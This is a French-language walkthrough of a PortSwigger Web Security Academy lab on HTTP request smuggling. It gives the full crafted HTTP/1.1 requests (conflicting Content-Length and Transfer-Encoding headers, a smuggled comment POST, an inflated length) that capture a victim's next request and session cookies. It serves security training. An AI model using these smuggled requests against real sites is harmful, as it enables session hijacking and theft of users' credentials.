---
icon: right-left
---

# Capturer les requêtes d’autres utilisateurs

### Exploiting HTTP request smuggling to capture other users' requests

{% embed url="https://portswigger.net/web-security/request-smuggling/exploiting/lab-capture-other-users-requests" %}

Le laboratoire met en place un serveur front-end et un serveur back-end. Le front-end **ne prend pas en charge le chunked encoding**.\
L’objectif est de **smuggler** une requête vers le back-end afin que **la requête du prochain utilisateur** soit **stockée par l’application**.\
Ensuite, il faut **récupérer cette requête** et utiliser les **cookies de la victime** pour accéder à son compte.

Le laboratoire simule un utilisateur victime : toutes les quelques requêtes POST envoyées, la victime exécute sa propre requête.\
Il est parfois nécessaire de répéter l’attaque plusieurs fois.

> Bien que le lab permette l’HTTP/2, la solution doit obligatoirement utiliser **HTTP/1**, car certaines techniques ne sont possibles que dans ce protocole.
>
> Le front-end interprète **Content-Length**, tandis que le back-end traite **Transfer-Encoding: chunked**, créant un décalage exploitable.
>
> L’extension Burp _HTTP Request Smuggler_ peut aider à corriger manuellement les longueurs.

#### 1. **Requête interprétée par le front-end**

Le front-end lit `Content-Length: 13`, puis voit aussi `Transfer-Encoding: chunked` :

```http
Content-Type: application/x-www-form-urlencoded
Content-Length: 13
Transfer-Encoding: chunked

0

postId=6
```

On ajoute ensuite, après la fin du chunk (`0`), une requête supplémentaire destinée au back-end.

<figure><img src="../../.gitbook/assets/{93FFD63E-6930-4F60-9DF0-AD8C5E0A855C}.png" alt=""><figcaption></figcaption></figure>

#### 2. **Injection d’une requête POST pour publier un commentaire**

Tu construis une requête smuggled contenant une seconde requête complète :

```http
POST / HTTP/1.1
Host: 0a36007e032121be824c43d100150069.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 285
Transfer-Encoding: chunked

0

postId=6
POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: session=jjCIZY2wVTQVhJ6tfWqnEV3pftTw4Rus
Content-Length: 130
csrf=MWV1glEz7sP3FB0WKoGENl7Jk7EvMoqA&postId=6&comment=test&name=test&email=test%40test.com&website=http%3A%2F%2Ftest.com
```

Résultat :\
La requête smuggled est traitée comme si elle provenait de votre propre session, et l’application publie le commentaire.

<figure><img src="../../.gitbook/assets/{8843211B-4439-42E0-9144-2F44B8B84C1B}.png" alt=""><figcaption></figcaption></figure>

#### 3. **Forcer la victime à publier un commentaire**

Tu modifies le corps pour :

{% code overflow="wrap" %}
```http
csrf=MWV1glEz7sP3FB0WKoGENl7Jk7EvMoqA&postId=6&comment=HackedByJordan&name=test&email=test%40test.com&website=http%3A%2F%2Ftest.com
```
{% endcode %}

```http
POST / HTTP/1.1
Host: 0a36007e032121be824c43d100150069.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 287
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: session=jjCIZY2wVTQVhJ6tfWqnEV3pftTw4Rus
Content-Length: 134

csrf=MWV1glEz7sP3FB0WKoGENl7Jk7EvMoqA&postId=7&comment=HackedByJordan&name=test&email=test%40test.com&website=http%3A%2F%2Ftest.com
```

et envoies une requête similaire.\
Lors du rechargement, l’application affiche **Thanks for your comment**, ce qui indique que la victime a publié ce commentaire.

<figure><img src="../../.gitbook/assets/{E8F8B551-3EDC-4093-A704-DE678BE2280B}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{99F1158C-338E-4999-9A79-62594A94CF36}.png" alt=""><figcaption></figcaption></figure>

#### 4. **Préparer la capture de la requête de la victime**

Pour capturer la requête entière de l’utilisateur victime, tu augmentes fortement le `Content-Length` afin que le back-end consomme la requête suivante comme contenu :

```http
Content-Length: 1000

csrf=MWV1glEz7sP3FB0WKoGENl7Jk7EvMoqA&postId=4&name=test&email=test%40test.com&website=http%3A%2F%2Ftest.com&comment=HACKED
```

La prochaine requête envoyée par la victime est alors absorbée dans le corps attendu…\
et elle devient **consultable dans le stockage de l’application**.

<figure><img src="../../.gitbook/assets/{6876BA0B-A425-4EF5-9C57-A42417B48CEF}.png" alt=""><figcaption></figcaption></figure>
